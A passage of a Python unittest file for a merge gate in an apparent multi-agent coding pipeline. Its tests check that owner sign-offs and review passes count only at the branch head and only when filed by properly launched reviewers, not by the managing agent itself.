    def test_a_merge_of_a_branch_that_is_not_the_base_is_refused(self):
        self.git("checkout", "-q", "-b", "other", "base")
        self.commit_push({"other.js": "o()\n"})
        self.git("checkout", "-q", "feat")
        self.git("merge", "-q", "--no-ff", "-m", "Merge other into feat", "other")
        self.git("push", "-q", "origin", "feat")
        self.refused_sign(self.sign_gate())


@only_own
class TestSignDeltaScope(Gate):
    """Owner 2026-12-10 ("2. ok"): his OWNER SIGN at an older commit still counts when what came after touches
    nothing that plans a sign. Every other head block keeps needing the head."""

    SIGN_ARGS = ("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it", "--means", "merge t")
    NEW_LINE = r"^OWNER SIGN: pass \(by owner\) at [0-9a-f]{12}, delta %d files, none in its paths$"

    def signed_locks(self, files=None):
        """Two lockfiles planned a sign; the owner signs this commit; every other block passes."""
        self.commit_push(files or {"package-lock.json": '{"a": 2}\n', "Gemfile.lock": "x 1\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW", "MODULE TESTS")
        self.ok(*self.SIGN_ARGS)

    def after_delta(self, files, review=True):
        self.commit_push(files)
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS")
        if review:
            self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")

    def test_a_delta_outside_the_sign_paths_keeps_the_sign(self):
        self.signed_locks()
        self.after_delta({"app.js": "z()\n", "notes.md": "hi\n"})
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines() if re.match(self.NEW_LINE % 2, l)], r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")

    def test_a_delta_that_touches_a_sign_path_is_refused(self):
        self.signed_locks()
        self.after_delta({"package-lock.json": '{"a": 3}\n'})
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines()
                         if re.match(r"^OWNER SIGN: pass at \w+, not at the head \w+, not accepted \(delta touches .*\)$", l)], r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: OWNER SIGN not at the head")

    def test_a_delta_with_another_trigger_file_is_refused(self):
        self.signed_locks()
        self.after_delta({"yarn.lock": "y 1\n"})
        self.assertEqual(self.gate().returncode, 1)

    def test_a_delta_that_fully_reverts_a_signed_file_is_refused(self):
        self.signed_locks()
        self.git("rm", "-q", "Gemfile.lock")
        self.git("commit", "-q", "-m", "revert the second lock")
        self.git("push", "-q", "origin", "HEAD")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.gate()                      # package-lock.json still plans the sign at the head
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: OWNER SIGN not at the head")

    def test_a_sign_planned_only_by_the_brief_keeps_the_head_rule(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.all_pass_but()
        self.ok(*self.SIGN_ARGS)
        self.after_delta({"app.js": "z()\n"})
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines()
                         if re.match(r"^OWNER SIGN: pass at \w+, not at the head \w+, not accepted "
                                     r"\(sign planned by the brief, not by paths: head rule\)$", l)], r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: OWNER SIGN not at the head")

    def test_a_brief_planned_sign_with_a_lockfile_keeps_the_head_rule(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.signed_locks()
        self.after_delta({"app.js": "z()\n"})
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("(sign planned by the brief, not by paths: head rule)", r.stdout)

    def test_the_refusal_names_what_the_delta_touches(self):
        self.signed_locks()
        self.after_delta({"package-lock.json": '{"a": 3}\n'})
        r = self.gate()
        self.assertIn("(delta touches MODULE TESTS: package-lock.json)", r.stdout)

    def test_a_pr_review_at_an_older_commit_is_still_refused(self):
        self.signed_locks()
        self.after_delta({"app.js": "z()\n"}, review=False)
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines() if re.match(self.NEW_LINE % 1, l)], r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines()
                         if re.match(r"^PR REVIEW: pass at \w+, not at the head \w+, not accepted$", l)], r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: PR REVIEW not at the head")

    def test_a_signed_commit_not_on_the_branch_is_refused(self):
        self.commit_push({"package-lock.json": '{"a": 2}\n'})
        self.git("checkout", "-q", "-b", "side", "base")
        self.commit_push({"other.js": "o()\n"}, push=False)
        side = self.head()
        self.git("checkout", "-q", "feat")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW", "MODULE TESTS")
        self.ok(*self.SIGN_ARGS, "--commit", side)
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines() if "not a commit of this branch" in l], r.stdout)

    def test_a_git_error_while_reading_the_delta_refuses(self):
        sys.path.insert(0, BIN)
        import agent_checks
        self.assertIsNone(agent_checks.sign_delta(os.path.join(self.repo.base, "no-such-folder"), "abc", "def"))
        self.assertIsNone(agent_checks.sign_delta(self.repo.dir, "0" * 40, self.head()))


def minute(delta_s=0):
    return time.strftime("%Y-%m-%d %H:%M", time.localtime(time.time() + delta_s))


def bin_module(name):
    path = os.path.join(ROOT, "bin")
    if path not in sys.path:
        sys.path.insert(0, path)
    return __import__(name)


class TestLaunchBlockNames(unittest.TestCase):
    """gate-launch-per-block rule 1: the blocks a launch description names (the prompt is never read)."""

    def names(self, kind, desc, task="t"):
        return list(bin_module("agent_blocks").launch_blocks(kind, desc, task))

    def test_full_names(self):
        for kind, desc, want in (
                ("check-deputy", "t Check: FLOW CHECK", ["FLOW CHECK"]),
                ("check-deputy", "t Check: UI CHECK", ["UI CHECK"]),
                ("check-deputy", "t  Check:  FLOW  CHECK, UI CHECK", ["FLOW CHECK", "UI CHECK"]),
                ("check-deputy", "t Check: FLOW CHECK, no UI CHECK", ["FLOW CHECK", "UI CHECK"]),
                ("reviewer", "t Review: CORE REVIEW", ["CORE REVIEW"]),
                ("reviewer", "t Review: PR REVIEW", ["PR REVIEW", "SECURITY", "CONTRACT CHECK"])):
            with self.subTest(desc=desc):
                self.assertEqual(self.names(kind, desc), want)

    def test_no_clear_name_is_empty(self):
        for kind, desc in (
                ("check-deputy", "t Check"), ("reviewer", "t Review"), ("reviewer", "t Review: PR + CORE"),
                ("reviewer", "t Review: SPEC REVIEW"), ("check-deputy", "t Check: RELEASE SMOKE"),
                ("check-deputy", "t Check: FLOW and UI CHECK"), ("check-deputy", "t Check: FLOW/UI CHECK"),
                ("check-deputy", "t Check: UI CHECK + flow check"), ("check-deputy", "t Check: flow check"),
                ("check-deputy", "t Check: UI-CHECK"), ("reviewer", "t Review: PR REVIEW of the security fix"),
                ("reviewer", "t Review: UI CHECK"), ("fast-lane-deputy", "t Deputy: UI CHECK"),
                ("worker", "t Dev: PR REVIEW")):
            with self.subTest(desc=desc):
                self.assertEqual(self.names(kind, desc), [])

    def test_the_task_name_is_dropped(self):
        self.assertEqual(self.names("check-deputy", "login-flow Check: UI CHECK", "login-flow"), ["UI CHECK"])


@only_own
class TestLaunchPerBlock(TestGate):
    """gate-launch-per-block (F7): a pass is judged against the newest launch for its own block."""

    NOW = {"AGENT_FAKE_NOW": "2099-01-01 11:00"}

    def setUp(self):
        super().setUp()
        self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK")

    def records(self, *rows):
        """(kind, "HH:MM"[, blocks[, by]]); blocks left out = an old record with no field."""
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        with open(os.path.join(gd, "agent_launches.jsonl"), "w") as fh:
            for row in rows:
                rec = {"task": "t", "type": row[0], "by": row[3] if len(row) > 3 else "main",
                       "at": "2099-01-01 " + row[1]}
                if len(row) > 2:
                    rec["blocks"] = row[2]
                fh.write(json.dumps(rec) + "\n")

    def filed(self, block, at):
        self.ok("check", "t", block, "pass", "--by", "t Judge", "--evidence", "read it",
                env={"AGENT_FAKE_NOW": "2099-01-01 " + at})

    def verdict(self):
        return self.gate(env=self.NOW).stdout.splitlines()

    def base_passes(self, pr="10:05"):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        if pr:
            self.filed("PR REVIEW", pr)

    def assertPass(self):
        lines = self.verdict()
        self.assertEqual(lines[-1], "GATE PASS t", "\n".join(lines))

    def assertNotLaunched(self, block, lines=None):
        lines = lines or self.verdict()
        kind = "reviewer" if "REVIEW" in block else "check deputy"
        self.assertIn("%s: no %s launched by the main manager for t, not accepted" % (block, kind), lines)

    REV = ("reviewer", "10:00")

    def test_a_second_deputy_for_the_other_block_keeps_the_first_pass(self):
        self.base_passes()
        self.records(self.REV, ("check-deputy", "10:00", ["FLOW CHECK"]), ("check-deputy", "10:12", ["UI CHECK"]))
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:20")
        self.assertPass()

    def test_one_launch_for_both_and_a_pass_in_the_launch_minute(self):
        self.base_passes()
        self.records(self.REV, ("check-deputy", "10:12", ["FLOW CHECK", "UI CHECK"]))
        self.filed("FLOW CHECK", "10:12")
        self.filed("UI CHECK", "10:20")
        self.assertPass()

    def test_a_core_review_launch_keeps_the_pr_pass(self):
        self.base_passes()
        self.records(("reviewer", "10:00", ["PR REVIEW", "SECURITY", "CONTRACT CHECK"]),
                     ("reviewer", "10:30", ["CORE REVIEW"]), ("check-deputy", "10:00"))
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:10")
        self.assertPass()

    def test_a_resumed_deputy_files_at_the_new_head(self):
        self.base_passes(pr=None)
        self.records(self.REV, ("check-deputy", "10:00", ["FLOW CHECK", "UI CHECK"]))
        self.filed("FLOW CHECK", "10:10")
        self.commit_push({"app.js": "z()\n"})
        self.base_passes(pr="10:30")
        self.filed("FLOW CHECK", "10:30")
        self.filed("UI CHECK", "10:30")
        self.assertPass()

    def test_a_newer_launch_of_the_same_block_needs_a_new_pass(self):
        self.base_passes()
        self.records(self.REV, ("check-deputy", "10:00", ["FLOW CHECK"]), ("check-deputy", "10:12", ["UI CHECK"]),
                     ("check-deputy", "10:15", ["FLOW CHECK"]))
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:20")
        lines = self.verdict()
        self.assertNotLaunched("FLOW CHECK", lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: FLOW CHECK not launched by the main manager")

    def test_a_launch_of_the_other_block_only(self):
        self.base_passes()
        self.records(self.REV, ("check-deputy", "10:00", ["UI CHECK"]))
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:10")
        self.assertNotLaunched("FLOW CHECK")

    def test_a_fix_round_refuses_the_old_pass_by_the_head_rule(self):
        self.base_passes(pr=None)
        self.records(self.REV, ("check-deputy", "10:00", ["FLOW CHECK"]), ("check-deputy", "10:30", ["UI CHECK"]))
        self.filed("FLOW CHECK", "10:10")
        self.commit_push({"app.js": "z()\n"})
        self.base_passes(pr="10:40")
        self.filed("UI CHECK", "10:40")
        lines = self.verdict()
        self.assertTrue([l for l in lines if l.startswith("FLOW CHECK: pass at ") and "not at the head" in l], lines)

    def test_no_launch_by_the_main_manager(self):
        self.base_passes()
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:10")
        both = ["FLOW CHECK", "UI CHECK"]
        for rows in ([], [("check-deputy", "10:00", both, "tm")], [("worker", "10:00", both)]):
            with self.subTest(rows=rows):
                self.records(self.REV, *rows)
                self.assertNotLaunched("FLOW CHECK")

    def test_a_record_with_no_known_block_counts_for_every_block(self):
        self.base_passes()
        self.filed("FLOW CHECK", "10:10")
        self.filed("UI CHECK", "10:20")
        for extra in ((), (None,), ("UI CHECK",), ([],), (["FOO"],)):
            with self.subTest(blocks=extra):
                self.records(self.REV, ("check-deputy", "10:00") + extra)
                self.assertPass()
                self.records(self.REV, ("check-deputy", "10:00", ["FLOW CHECK", "UI CHECK"]),
                             ("check-deputy", "10:15") + extra)
                self.assertNotLaunched("FLOW CHECK")

    def gate_change(self):
        """A gate change with a CORE REVIEW pass at 10:05 at the current head."""
        self.commit_push({"bin/agent_checks.py": "# a\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS", "GUARD TESTS")
        self.filed("CORE REVIEW", "10:05")

    def test_a_gate_change_old_core_pass_is_refused_by_the_head_rule(self):
        self.gate_change()
        at = self.git("rev-parse", "HEAD").strip()
        self.commit_push({"bin/agent_checks.py": "# b, the fix\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS", "GUARD TESTS")
        self.filed("PR REVIEW", "10:40")
        self.records(("reviewer", "10:00", ["CORE REVIEW"]), ("reviewer", "10:30", ["PR REVIEW"]))
        lines = self.verdict()
        head = self.git("rev-parse", "HEAD").strip()
        self.assertIn("CORE REVIEW: pass at %s, not at the head %s, not accepted" % (at[:12], head[:12]), lines)
        self.assertNotIn("PR REVIEW: a gate change needs a launched reviewer", lines)

    def test_a_gate_change_reads_the_block_for_pr_review(self):
        self.gate_change()
        self.filed("PR REVIEW", "10:05")
        self.records(("reviewer", "10:00"), ("reviewer", "10:30", ["CORE REVIEW"]))
        lines = self.verdict()
        self.assertIn("CORE REVIEW: a gate change needs a launched reviewer", lines)
        self.assertNotIn("PR REVIEW: a gate change needs a launched reviewer", lines)

    def test_one_pr_review_launch_covers_security_and_contract(self):
        self.commit_push({"agent_repo.conf": "api_paths=apps/api/**\nui_paths=apps/web/**\n",
                          "apps/api/users.ts": "a()\n", "apps/web/page.ts": "a()\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.records(("reviewer", "10:00", ["PR REVIEW", "SECURITY", "CONTRACT CHECK"]))
        for b in ("PR REVIEW", "SECURITY", "CONTRACT CHECK"):
            self.filed(b, "10:10")
        lines = self.verdict()
        for b in ("PR REVIEW", "SECURITY", "CONTRACT CHECK"):
            self.assertIn("%s: pass (by t Judge)" % b, lines)

    def test_batch_review_counts_every_newer_reviewer_launch(self):
        checks = bin_module("agent_checks")
        launches = [("reviewer", "main", "2099-01-01 10:30", ("CORE REVIEW",))]
        self.assertFalse(checks.launched(launches, "reviewer", "2099-01-01 10:10"))
        self.assertTrue(checks.launched(launches, "reviewer", "2099-01-01 10:30"))


@only_own
class TestCoreReviewAtTheHead(TestLaunchPerBlock):
    """core-review-at-head: a CORE REVIEW pass counts only at the head being merged, on any diff; its
    launch is read by block."""

    TOOLS = ("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS", "GUARD TESTS")
    NOT_LAUNCHED = "CORE REVIEW: a gate change needs a launched reviewer"

    def setUp(self):
        TestGate.setUp(self)
        self.ok("todo", "checks", "t", "CORE REVIEW")
        self.git("branch", "trunk", "base")
        self.git("push", "-q", "origin", "trunk")

    def head(self):
        return self.git("rev-parse", "HEAD").strip()

    def make_gate_change(self):
        self.commit_push({"bin/agent_checks.py": "# a\n"})

    def all_but_core(self):
        """Every other block passes at the head, so only CORE REVIEW can refuse."""
        self.passes(*self.TOOLS)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Judge", "--evidence", "read it")

    def core(self, *extra):
        self.ok("check", "t", "CORE REVIEW", "pass", "--by", "t Judge", "--evidence", "read the core", *extra)

    def trunk_gate(self):
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "origin/trunk")
        return r.stdout.splitlines()

    def trunk_commit(self, files):
        self.git("checkout", "-q", "trunk")
        self.commit_push(files)
        self.git("checkout", "-q", "feat")

    def merge_trunk(self, resolved=None):
        """Merge trunk into feat; `resolved` = files written into the merge commit (an edit or a conflict's answer)."""
        subprocess.run(["git", "-C", self.repo.dir, "merge", "-q", "--no-ff", "--no-commit", "trunk"],
                       capture_output=True)
        if resolved:
            self.write(resolved)
            self.git("add", *resolved)
        self.git("commit", "-q", "-m", "Merge trunk into feat")
        self.git("push", "-q", "origin", "feat")

    def accepted(self):
        lines = self.trunk_gate()
        self.assertEqual(lines[-1], "GATE PASS t", "\n".join(lines))

    def not_at_the_head(self, at):
        lines = self.trunk_gate()
        self.assertIn("CORE REVIEW: pass at %s, not at the head %s, not accepted" % (at[:12], self.head()[:12]), lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW not at the head", "\n".join(lines))

    def merge_changed_code(self):
        lines = self.trunk_gate()
        self.assertIn("CORE REVIEW: the merge after the review changed code (%s): review the new head"
                      % self.head()[:12], lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW merge changed code", "\n".join(lines))

    def moves_after_the_pass(self):
        """Examples 1 to 6 in turn; every round files CORE REVIEW at its head, then the branch moves."""
        self.all_but_core()
        self.core()
        with self.subTest("at the head"):
            self.accepted()
        for name, files in (("a code commit", {"app.js": "z()\n"}), ("a .md-only commit", {"notes.md": "hi\n"}),
                            ("a test-only commit", {"tests/test_app.py": "# t\n"})):
            with self.subTest(name):
                self.core()
                at = self.head()
                self.commit_push(files)
                self.all_but_core()
                self.not_at_the_head(at)
        self.core()
        with self.subTest("a clean base merge"):
            self.trunk_commit({"other.js": "o()\n"})
            self.merge_trunk()
            self.all_but_core()
            self.accepted()
        for name, theirs, resolved in (
                ("an edited base merge", {"more.js": "m()\n"}, {"app.js": "edited()\n"}),
                ("a conflicted base merge", {"app.js": "t()\n"}, {"app.js": "q()\n"})):
            with self.subTest(name):
                self.core()
                self.trunk_commit(theirs)
                self.merge_trunk(resolved)
                self.all_but_core()
                self.merge_changed_code()

    def test_a_plain_diff_core_pass_holds_only_at_the_head(self):
        self.moves_after_the_pass()

    def test_a_gate_change_core_pass_holds_only_at_the_head(self):
        self.make_gate_change()
        self.moves_after_the_pass()

    def no_commit_and_another_branch(self):
        self.git("checkout", "-q", "-b", "side", "base")
        self.commit_push({"other.js": "o()\n"}, push=False)
        side = self.head()
        self.git("checkout", "-q", "feat")
        self.all_but_core()
        with self.subTest("another branch's commit"):
            self.core("--commit", side)
            lines = self.trunk_gate()
            self.assertIn("CORE REVIEW: pass at %s, not a commit of this branch (head %s), not accepted"
                          % (side[:12], self.head()[:12]), lines)
            self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW not on this branch", "\n".join(lines))
        with self.subTest("no commit"):
            with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:     # appended by hand, no `at`
                fh.write("CHECK t CORE REVIEW: pass | by t Judge | read it | %s\n" % minute(60))
            lines = self.trunk_gate()
            self.assertIn("CORE REVIEW: pass with no commit, not accepted", lines)
            self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW no commit", "\n".join(lines))

    def test_a_plain_diff_core_pass_needs_a_commit_of_this_branch(self):
        self.no_commit_and_another_branch()

    def test_a_gate_change_core_pass_needs_a_commit_of_this_branch(self):
        self.make_gate_change()
        self.no_commit_and_another_branch()

    def test_a_pr_only_relaunch_leaves_core_to_the_head_rule(self):
        self.make_gate_change()
        self.passes(*self.TOOLS)
        self.filed("CORE REVIEW", "10:05")
        at = self.head()
        self.commit_push({"bin/agent_checks.py": "# b, the fix\n"})
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:40")
        self.records(("reviewer", "10:00", ["PR REVIEW", "CORE REVIEW"]), ("reviewer", "10:30", ["PR REVIEW"]))
        with self.subTest("the old CORE pass"):
            lines = self.verdict()
            self.assertIn("CORE REVIEW: pass at %s, not at the head %s, not accepted"
                          % (at[:12], self.head()[:12]), lines)
            self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW not at the head", "\n".join(lines))
        with self.subTest("plus CORE at the new head, before the PR-only launch"):
            self.filed("CORE REVIEW", "10:20")
            self.assertPass()

    def test_a_gate_change_core_pass_needs_the_newest_launch_for_core(self):
        self.make_gate_change()
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:40")
        self.filed("CORE REVIEW", "10:05")
        pr_only = ["PR REVIEW", "SECURITY", "CONTRACT CHECK"]
        for name, rows in (
                ("a newer CORE launch", [("reviewer", "10:00", ["PR REVIEW", "CORE REVIEW"]),
                                         ("reviewer", "10:30", ["CORE REVIEW"])]),
                ("the only launch is named PR REVIEW", [("reviewer", "10:00", pr_only)])):
            with self.subTest(name):
                self.records(*rows)
                lines = self.verdict()
                self.assertIn(self.NOT_LAUNCHED, lines)
                self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW needs a launched reviewer (gate change)",
                                 "\n".join(lines))
        with self.subTest("a launch naming no block"):
            self.records(("reviewer", "10:00"))
            self.assertPass()

    def test_a_plain_diff_core_pass_refuses_a_pr_review_launch(self):
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:05")
        self.filed("CORE REVIEW", "10:05")
        self.records(("reviewer", "10:00", ["PR REVIEW", "SECURITY", "CONTRACT CHECK"]))
        lines = self.verdict()
        self.assertNotLaunched("CORE REVIEW", lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW not launched by the main manager", "\n".join(lines))

    def core_by(self, by):
        self.ok("check", "t", "CORE REVIEW", "pass", "--by", by, "--evidence", "read the core",
                env={"AGENT_FAKE_NOW": "2099-01-01 10:05"})

    def test_a_plain_diff_core_pass_needs_a_launched_reviewer_and_never_the_main_manager(self):
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:05")
        self.records(("reviewer", "10:00"))
        with self.subTest("by the reviewer, a launch naming no block"):
            self.core_by("t Judge")
            self.assertPass()
        for by in ("main", "auto-pipeline Manager", "main manager"):
            with self.subTest(by=by):
                self.core_by(by)
                lines = self.verdict()
                self.assertIn("CORE REVIEW: pass by the main manager (%s), not accepted: a launched reviewer files it"
                              % by, lines)
                self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW by the main manager", "\n".join(lines))

    def test_a_gate_change_core_pass_by_the_main_manager_keeps_the_gate_change_words(self):
        self.make_gate_change()
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:05")
        self.records(("reviewer", "10:00"))
        self.core_by("auto-pipeline Manager")
        lines = self.verdict()
        self.assertIn(self.NOT_LAUNCHED, lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: CORE REVIEW needs a launched reviewer (gate change)",
                         "\n".join(lines))

    def test_a_plain_diff_fix_round_takes_the_resumed_reviewers_new_pass(self):
        self.all_but_core()
        self.records(("reviewer", "10:00", ["PR REVIEW", "CORE REVIEW"]))
        self.filed("PR REVIEW", "10:05")
        self.filed("CORE REVIEW", "10:05")
        at = self.head()
        self.commit_push({"fix.js": "z()\n"})
        self.passes(*self.TOOLS)
        self.filed("PR REVIEW", "10:40")
        with self.subTest("the old CORE pass"):
            lines = self.verdict()
            self.assertIn("CORE REVIEW: pass at %s, not at the head %s, not accepted"
                          % (at[:12], self.head()[:12]), lines)
        with self.subTest("filed again at the new head"):
            self.filed("CORE REVIEW", "10:40")
            self.assertPass()


@only_own
class TestManagerFilesReviewBlocks(TestLaunchPerBlock):
    """manager-files-review-blocks: once a reviewer or check deputy was launched, the main manager's own pass line
    of its block does not count; only PR REVIEW in the fast lane is the main manager's."""

    MANAGERS = ("main", "auto-pipeline Manager", "manager")
    REVIEWER_BLOCKS = ("PR REVIEW", "SECURITY", "CONTRACT CHECK")
    CHECK_BLOCKS = ("FLOW CHECK", "UI CHECK")
    ALL_PLAN = "PR REVIEW,SECURITY,CONTRACT CHECK,FLOW CHECK,UI CHECK,CORE REVIEW"
    LAUNCHED = (("reviewer", "10:00"), ("check-deputy", "10:00"))

    def by(self, block, who, at="10:05"):
        self.ok("check", "t", block, "pass", "--by", who, "--evidence", "read it",
                env={"AGENT_FAKE_NOW": "2099-01-01 " + at})

    def lines(self):
        return self.gate("--checks", self.ALL_PLAN, env=self.NOW).stdout.splitlines()

    def refusal(self, block, who):
        kind = "check deputy" if block in self.CHECK_BLOCKS else "reviewer"
        return "%s: pass by the main manager (%s), not accepted: a launched %s files it" % (block, who, kind)

    def assertRefusedByMain(self, block, who, lines):
        self.assertIn(self.refusal(block, who), lines)
        self.assertIn("%s by the main manager" % block, lines[-1])

    def fast_lane(self, *launches):
        self.ok("todo", "builder", "t", "t Deputy")
        self.records(("fast-lane-deputy", "10:00"), *launches)

    def tools(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")

    def test_full_lane_with_a_launch_only_the_launched_agent_files(self):
        self.tools()
        self.records(*self.LAUNCHED)
        for blocks, agent in ((self.REVIEWER_BLOCKS, "t Review"), (self.CHECK_BLOCKS, "t Check")):
            for block in blocks:
                for who in self.MANAGERS:
                    with self.subTest(block=block, by=who):
                        self.by(block, who)
                        self.assertRefusedByMain(block, who, self.lines())
                with self.subTest(block=block, by=agent):
                    self.by(block, agent)
                    self.assertIn("%s: pass (by %s)" % (block, agent), self.lines())

    def test_full_lane_with_nothing_launched(self):
        self.tools()
        self.records()
        for who, want in (("main", self.refusal("PR REVIEW", "main")),
                          ("auto-pipeline Manager", self.refusal("PR REVIEW", "auto-pipeline Manager")),
                          ("t Review", "PR REVIEW: no reviewer launched by the main manager for t, not accepted")):
            with self.subTest(by=who):
                self.by("PR REVIEW", who)
                self.assertIn(want, self.lines())

    def test_fast_lane_pr_review_is_the_main_managers(self):
        self.tools()
        self.fast_lane()
        for who in ("auto-pipeline Manager", "manager"):
            with self.subTest(by=who):
                self.by("PR REVIEW", who)
                lines = self.gate(env=self.NOW).stdout.splitlines()
                self.assertIn("PR REVIEW: pass (by %s)" % who, lines)
                self.assertEqual(lines[-1], "GATE PASS t", "\n".join(lines))

    def test_fast_lane_security_and_contract_are_the_reviewers(self):
        self.tools()
        self.fast_lane(("reviewer", "10:00"))
        for block in ("SECURITY", "CONTRACT CHECK"):
            for who in self.MANAGERS:
                with self.subTest(block=block, by=who):
                    self.by(block, who)
                    self.assertRefusedByMain(block, who, self.lines())

    def test_the_main_manager_filing_over_the_reviewer_needs_the_reviewer_again(self):
        self.tools()
        self.records(*self.LAUNCHED)
        for who, at, want in (("t Review", "10:05", "PR REVIEW: pass (by t Review)"),
                              ("main", "10:10", self.refusal("PR REVIEW", "main")),
                              ("t Review", "10:15", "PR REVIEW: pass (by t Review)")):
            with self.subTest(by=who, at=at):
                self.by("PR REVIEW", who, at)
                self.assertIn(want, self.lines())

    def test_the_builder_words_stay(self):
        self.tools()
        self.records(*self.LAUNCHED)
        for builder, who in (("", "t Task Manager"), ("main", "auto-pipeline Manager")):
            if builder:
                self.ok("todo", "builder", "t", builder)
            for block in self.REVIEWER_BLOCKS + self.CHECK_BLOCKS + ("CORE REVIEW",):
                with self.subTest(block=block, by=who):
                    self.by(block, who)
                    self.assertIn("%s: pass by the builder (%s), not accepted" % (block, who), self.lines())

    def test_a_gate_change(self):
        self.commit_push({"bin/agent_checks.py": "# a\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS", "GUARD TESTS")
        self.records(*self.LAUNCHED)
        for block in self.REVIEWER_BLOCKS + ("CORE REVIEW",):
            with self.subTest(block=block):
                self.by(block, "auto-pipeline Manager")
                self.assertIn("%s: a gate change needs a launched reviewer" % block, self.lines())
        for block in self.CHECK_BLOCKS:
            with self.subTest(block=block):
                self.by(block, "auto-pipeline Manager")
                self.assertRefusedByMain(block, "auto-pipeline Manager", self.lines())


@only_own
class TestF2Launches(TestGate):
    def launches_file(self):
        return os.path.join(self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip(),
                            "agent_launches.jsonl")

    def set_launch(self, by, at="2000-01-01 00:00"):
        with open(self.launches_file(), "w") as fh:
            fh.write(json.dumps({"task": "t", "type": "reviewer", "by": by, "at": at}) + "\n")

    def review(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")

    def test_no_launch_record_is_refused(self):
        os.remove(self.launches_file())
        self.review()
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: no reviewer launched by the main manager for t, not accepted", r.stdout.splitlines())

    def test_a_reviewer_the_builder_launched_does_not_count(self):
        self.set_launch("tm")
        self.review()
        self.assertEqual(self.gate().returncode, 1)

    def test_a_pass_older_than_the_launch_does_not_count(self):
        self.review()
        self.set_launch("main", at="2099-01-01 00:00")
        self.assertEqual(self.gate().returncode, 1)

    def test_with_the_record_it_passes(self):
        self.review()
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_the_fake_clock_only_in_tests(self):
        self.ok("check", "t", "BUILD", "pass", "--by", "tm", "--evidence", OKF,
                env={"AGENT_TESTING": "", "AGENT_FAKE_NOW": "2030-01-01 00:00"})
        last = [l for l in self.state().splitlines() if l.startswith("CHECK t BUILD")][-1]
        self.assertNotIn("2030-01-01", last)


@only_own
class TestSecurityGate(TestGate):
    """phase-a-design-lane example 5: the gate refuses a task whose plan has SECURITY (or CONTRACT CHECK) and no
    such result line; it passes once the reviewer files it."""

    def api_diff(self, ui=False):
        files = {"agent_repo.conf": "api_paths=apps/api/**\nui_paths=apps/web/**\n",
                 "apps/api/users.ts": "a()\n"}
        if ui:
            files["apps/web/page.ts"] = "a()\n"
        self.commit_push(files)
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")

    def line(self, block, who="t Reviewer"):
